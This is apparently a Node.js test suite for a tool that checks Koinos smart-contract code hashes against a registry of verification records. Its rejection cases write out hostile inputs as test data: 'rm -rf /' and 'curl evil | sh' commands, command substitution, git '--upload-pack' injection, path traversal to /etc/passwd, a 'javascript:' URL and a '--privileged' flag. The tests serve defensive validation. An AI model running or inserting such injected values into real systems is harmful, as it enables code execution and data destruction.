import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { goodRecord } from './helpers.js';
import {
  STANDARD, buildIndex, isWebLink, checkContract, indexProblems, looksLikeWasm, normalizeCodeHash, readCodeInfo,
  rebuildCommand, recordProblems, registry, sha256Hex, sourceLinks, assertRecord,
} from '../src/verify.js';

const SHA = 'c665d3ec2d9a30de4237e302a4fd7a60ca73b9ef20055c394a63b3fa466d2cbe';
const OTHER = '9d4881d21fc7331d1d549f567cac3f6f4a0a7aa69ec3e149a34896bf1bba00ff';
const ADDRESS = '19GYjDBVXU7keLbYvMLazsGQn3GTWHjHkK';
const WALLET = '1BRmrUgtSQVUggoeE9weG4f7nidyydnYfQ';


test('code fingerprints are read in every form the chain or a person gives', () => {
  const multihash = Buffer.from(`1220${SHA}`, 'hex');
  for (const form of [
    SHA, SHA.toUpperCase(), `0x1220${SHA}`, `1220${SHA}`, `0x${SHA}`, ` ${SHA} `,
    multihash.toString('base64'), multihash.toString('base64url'), Buffer.from(SHA, 'hex').toString('base64'),
  ]) {
    assert.equal(normalizeCodeHash(form), SHA, form);
  }
  // The exact value mainnet returned for a live contract (A Few Pools pool, 2026-12-01), as koilib gives it.
  assert.equal(normalizeCodeHash('0x12202fc2ddae91e43b85f00300cb49f1a429052d6b281d4c5d4bbaa4c393df739e11'),
    '2fc2ddae91e43b85f00300cb49f1a429052d6b281d4c5d4bbaa4c393df739e11');
  for (const bad of [undefined, null, 12, '', '0x', SHA.slice(1), `${SHA}00`, `1221${SHA}`, 'not a hash!',
    Buffer.from(`1320${SHA}`, 'hex').toString('base64'), Buffer.alloc(31).toString('base64')]) {
    assert.equal(normalizeCodeHash(bad), null, String(bad));
  }
});

test('sha256Hex matches Node crypto, and refuses non-bytes and huge files', async () => {
  const bytes = new Uint8Array([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0]);
  assert.equal(await sha256Hex(bytes), createHash('sha256').update(bytes).digest('hex'));
  assert.equal(await sha256Hex(bytes), '93a44bbb96c751218e4c00d479e4c14358122a389acca16205b1e4d0dc5f9476');
  await assert.rejects(sha256Hex('text'), /bytes/);
  await assert.rejects(sha256Hex(new Uint8Array(5 * 1024 * 1024)), /too big/);
  assert.equal(looksLikeWasm(bytes), true);
  assert.equal(looksLikeWasm(new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8])), false);
  assert.equal(looksLikeWasm(new Uint8Array([0, 0x61, 0x73])), false);
});

function fakeProvider(answers) {
  return {
    calls: [],
    async invokeGetContractMetadata(id) {
      this.calls.push(id);
      const a = answers[id];
      if (a instanceof Error) throw a;
      return a;
    },
  };
}

test('readCodeInfo: a contract, a wallet, and odd answers', async () => {
  const provider = fakeProvider({
    [ADDRESS]: { value: { hash: `0x1220${SHA}`, system: true, authorizes_upload_contract: true } },
    [WALLET]: undefined,
  });
  assert.deepEqual(await readCodeInfo(provider, ADDRESS), {
    codeSha256: SHA, system: true,
    authorizes: { callContract: false, transactionApplication: false, uploadContract: true },
  });
  assert.equal(await readCodeInfo(provider, WALLET), null);
  assert.equal(await readCodeInfo(fakeProvider({ [WALLET]: { value: {} } }), WALLET), null);
  await assert.rejects(readCodeInfo(fakeProvider({ [ADDRESS]: { value: { hash: '0x1220abc' } } }), ADDRESS), /form this tool does not know/);
  await assert.rejects(readCodeInfo(provider, 'not-an-address'), /not a valid Koinos address/);
  await assert.rejects(readCodeInfo(provider, `${ADDRESS}x`), /not a valid Koinos address/);
  // A node error is passed on, never turned into "no contract".
  await assert.rejects(readCodeInfo(fakeProvider({ [ADDRESS]: new Error('node down') }), ADDRESS), /node down/);
});

test('a good record has no problems', () => {
  assert.deepEqual(recordProblems(goodRecord()), []);
  assert.deepEqual(recordProblems(goodRecord({ deployments: [{ network: 'mainnet', address: ADDRESS }], description: 'x' })), []);
  assert.deepEqual(recordProblems(goodRecord({ build: { ...goodRecord().build, workdir: '.' } })), []);
  assert.deepEqual(recordProblems(goodRecord({ license: 'LicenseRef-AFewPools-SourceAvailable' })), []);
  assert.deepEqual(recordProblems(goodRecord({ license: 'MIT OR Apache-2.0' })), []);
  assert.deepEqual(recordProblems(goodRecord({ app: { url: 'https://afewpools.com/roadmap.html', demo: 'https://afewpools.com/roadmap.html?demo=1', site: 'https://afewpools.com/' } })), []);
  const digest = `@sha256:${SHA}`;
  for (const image of [`node:22.12.0-bookworm${digest}`, `koinos/sdk-builder:1.2${digest}`, `ghcr.io/some-org/builder:v1${digest}`, `my_user/img.name:t${digest}`]) {
    assert.deepEqual(recordProblems(goodRecord({ build: { ...goodRecord().build, image } })), [], image);
  }
});

test('bad records are refused, each with a reason', () => {
  const b = goodRecord().build;
  const cases = {
    'not an object': [null, [], 'x'],
    standard: [goodRecord({ standard: 'other/1' })],
    codeSha256: [goodRecord({ codeSha256: SHA.toUpperCase() }), goodRecord({ codeSha256: `0x${SHA}` })],
    name: [goodRecord({ name: '' }), goodRecord({ name: 'x'.repeat(81) })],
    license: [goodRecord({ license: 'MIT; rm -rf /' })],
    'extra field': [goodRecord({ script: 'evil' })],
    source: [
      goodRecord({ source: { repo: 'http://github.com/a/b', commit: SHA.slice(0, 40) } }),
      goodRecord({ source: { repo: 'https://gitlab.com/a/b', commit: SHA.slice(0, 40) } }),
      goodRecord({ source: { repo: 'https://user:pass@github.com/a/b', commit: SHA.slice(0, 40) } }),
      goodRecord({ source: { repo: 'https://github.com/a/b/tree/main', commit: SHA.slice(0, 40) } }),
      goodRecord({ source: { repo: 'https://github.com/a/b', commit: 'main' } }),
      goodRecord({ source: { repo: 'https://github.com/a/b', commit: SHA.slice(0, 40), branch: 'x' } }),
      goodRecord({ source: { repo: 'https://github.com/a/b', commit: '--upload-pack=evil'.padEnd(40, 'a') } }),
    ],
    image: [
      goodRecord({ build: { ...b, image: 'node:20' } }), // not pinned to a digest
      goodRecord({ build: { ...b, image: 'evil.example.com/node:20@sha256:' + SHA } }), // unknown registry
      goodRecord({ build: { ...b, image: '--privileged' } }),
    ],
    paths: [
      goodRecord({ build: { ...b, workdir: '../outside' } }),
      goodRecord({ build: { ...b, workdir: '/etc' } }),
      goodRecord({ build: { ...b, output: '../../etc/passwd.wasm' } }),
      goodRecord({ build: { ...b, output: 'build/x.js' } }),
      goodRecord({ build: { ...b, output: 'build//x.wasm' } }),
      goodRecord({ build: { ...b, workdir: 'a\\b' } }),
    ],
    commands: [
      goodRecord({ build: { ...b, install: ['npm', 'ci'] } }), // not a list of commands
      goodRecord({ build: { ...b, install: [] } }),
      goodRecord({ build: { ...b, command: 'npm run build' } }),
      goodRecord({ build: { ...b, command: ['sh', '-c', 'curl evil | sh'] } }),
      goodRecord({ build: { ...b, command: ['npm', 'run', 'build && evil'] } }),
      goodRecord({ build: { ...b, command: ['npm', '$(evil)'] } }),
      goodRecord({ build: { ...b, extra: ['x'] } }),
    ],
    app: [
      goodRecord({ app: { url: 'javascript:alert(1)' } }),
      goodRecord({ app: { url: 'http://afewpools.com/' } }),
      goodRecord({ app: { url: 'https://user:pw@afewpools.com/' } }),
      goodRecord({ app: { url: 'https://afewpools.com/', demo: 'data:text/html,hi' } }),
      goodRecord({ app: { url: 'https://afewpools.com/', site: 'https://localhost/' } }),
      goodRecord({ app: { demo: 'https://afewpools.com/' } }),
      goodRecord({ app: { url: 'https://afewpools.com/', extra: 'x' } }),
      goodRecord({ app: 'https://afewpools.com/' }),
    ],
    deployments: [
      goodRecord({ deployments: [{ network: 'harbinger', address: ADDRESS }] }),
      goodRecord({ deployments: [{ network: 'mainnet', address: 'nope' }] }),
      goodRecord({ deployments: 'mainnet' }),
    ],
  };
  for (const [what, records] of Object.entries(cases)) {
    for (const record of records) {
      const problems = recordProblems(record);
      assert.ok(problems.length > 0, `${what}: ${JSON.stringify(record)?.slice(0, 200)}`);
    }
  }
  assert.throws(() => assertRecord(goodRecord({ name: '' })), /Not a valid verification record:\n- record\.name/);
});

function fakeRegistry(files) {
  const fetchImpl = async (url) => {
    const name = url.split('/').pop();
    if (files[name] instanceof Error) throw files[name];
    if (!(name in files)) return new Response('not found', { status: 404 });
    return new Response(typeof files[name] === 'string' ? files[name] : JSON.stringify(files[name]), { status: 200 });
  };
  return registry('https://example.test/records/', { fetchImpl });
}

test('registry: finds a record by fingerprint, and refuses damaged or mismatched ones', async () => {
  const reg = fakeRegistry({
    [`${SHA}.json`]: goodRecord(),
    [`${OTHER}.json`]: goodRecord(), // names a different fingerprint than its file name
    'index.json': buildIndex([goodRecord()]),
  });
  assert.equal((await reg.record(SHA)).name, 'Example contract');
  await assert.rejects(reg.record(OTHER), /damaged/);
  assert.equal(await fakeRegistry({}).record(SHA), null);
  await assert.rejects(fakeRegistry({ [`${SHA}.json`]: 'not json' }).record(SHA), /damaged/);
  await assert.rejects(fakeRegistry({ [`${SHA}.json`]: goodRecord({ name: '' }) }).record(SHA), /damaged/);
  await assert.rejects(fakeRegistry({ [`${SHA}.json`]: new TypeError('offline') }).record(SHA), /Could not reach/);
  await assert.rejects(reg.record('../index'), /64 hex/);
  assert.deepEqual((await reg.index()).records.map((r) => r.codeSha256), [SHA]);
  await assert.rejects(fakeRegistry({ 'index.json': { standard: 'x' } }).index(), /damaged/);
  await assert.rejects(fakeRegistry({}).index(), /HTTP 404/);
});

test('checkContract: verified, not verified, changed and not a contract', async () => {
  const listed = goodRecord({ deployments: [{ network: 'mainnet', address: ADDRESS }] });
  const reg = fakeRegistry({ [`${SHA}.json`]: listed, 'index.json': buildIndex([listed]) });
  const verified = await checkContract({
    provider: fakeProvider({ [ADDRESS]: { value: { hash: `0x1220${SHA}` } } }), address: ADDRESS, records: reg,
  });
  assert.equal(verified.status, 'verified');
  assert.equal(verified.record.codeSha256, SHA);
  assert.equal(verified.knownDeployment, true);

  // The same code at another address (anyone can deploy a copy): verified code, NOT a known deployment.
  const copy = await checkContract({
    provider: fakeProvider({ [WALLET]: { value: { hash: `0x1220${SHA}` } } }), address: WALLET, records: reg,
  });
  assert.equal(copy.status, 'verified');
  assert.equal(copy.knownDeployment, false);
  // On a test chain nothing is a known (mainnet) deployment.
  const testChain = await checkContract({
    provider: fakeProvider({ [ADDRESS]: { value: { hash: `0x1220${SHA}` } } }), address: ADDRESS, records: reg, network: 'test',
  });
  assert.equal(testChain.knownDeployment, false);

  // The same address now runs other code: it was verified, it is not now.
  const changed = await checkContract({
    provider: fakeProvider({ [ADDRESS]: { value: { hash: `0x1220${OTHER}` } } }), address: ADDRESS, records: reg,
  });
  assert.equal(changed.status, 'changed');
  assert.equal(changed.codeSha256, OTHER);
  assert.equal(changed.earlier[0].name, 'Example contract');

  // On a test chain, mainnet deployments mean nothing.
  const onTest = await checkContract({
    provider: fakeProvider({ [ADDRESS]: { value: { hash: `0x1220${OTHER}` } } }), address: ADDRESS, records: reg, network: 'test',
  });
  assert.equal(onTest.status, 'not-verified');

  const other = await checkContract({
    provider: fakeProvider({ [WALLET]: { value: { hash: `0x1220${OTHER}` } } }), address: WALLET, records: reg,
  });
  assert.equal(other.status, 'not-verified');

  const wallet = await checkContract({ provider: fakeProvider({}), address: WALLET, records: reg });
  assert.equal(wallet.status, 'not-a-contract');
});

test('index: built from the records, sorted, and checked', () => {
  const a = goodRecord({ codeSha256: OTHER, name: 'B' });
  const index = buildIndex([goodRecord(), a]);
  assert.equal(index.standard, STANDARD);
  assert.deepEqual(index.records.map((r) => r.codeSha256), [OTHER, SHA].sort());
  assert.deepEqual(indexProblems(index), []);
  assert.ok(indexProblems({ standard: STANDARD, records: [{ codeSha256: 'x', deployments: [] }] }).length > 0);
  assert.ok(indexProblems(null).length > 0);
  for (const bad of [[null], [{ network: 'mainnet', address: 'x' }], [{ network: 'test', address: '19GYjDBVXU7keLbYvMLazsGQn3GTWHjHkK' }]]) {
    assert.ok(indexProblems({ standard: STANDARD, records: [{ codeSha256: SHA, name: 'x', deployments: bad }] }).length > 0);
  }
});

test('isWebLink: plain https addresses only', () => {
  for (const good of ['https://afewpools.com/', 'https://a.b/c?d=1#e']) assert.equal(isWebLink(good), true, good);
  for (const bad of ['https://afewpools.com', 'http://a.b/', 'https://a.b:8080/', 'https://u@a.b/', 'https://localhost/',
    'https://a.b/ x', 'javascript:alert(1)', `https://a.b/${'x'.repeat(200)}`, 7, undefined]) {
    assert.equal(isWebLink(bad), false, String(bad));
  }
});

test('the index carries app links, and refuses bad ones', () => {
  const index = buildIndex([goodRecord({ app: { url: 'https://afewpools.com/', site: 'https://afewpools.com/' } })]);
  assert.deepEqual(index.records[0].app, { url: 'https://afewpools.com/', site: 'https://afewpools.com/' });
  assert.deepEqual(indexProblems(index), []);
  index.records[0].app.demo = 'javascript:alert(1)';
  assert.ok(indexProblems(index).length > 0);
});

test('links and the rebuild command', () => {
  assert.deepEqual(sourceLinks(goodRecord()), {
    commit: 'https://github.com/example/contracts/commit/d51d18c8e519954113c8756def383c70dd1659f0',
    tree: 'https://github.com/example/contracts/tree/d51d18c8e519954113c8756def383c70dd1659f0/contracts/votes',
  });
  assert.equal(sourceLinks(goodRecord({ build: { ...goodRecord().build, workdir: '.' } })).tree,
    'https://github.com/example/contracts/tree/d51d18c8e519954113c8756def383c70dd1659f0');
  assert.equal(rebuildCommand(SHA), `npm run verify-source -- rebuild ${SHA}`);
  assert.throws(() => rebuildCommand('; evil'), /64 hex/);
});
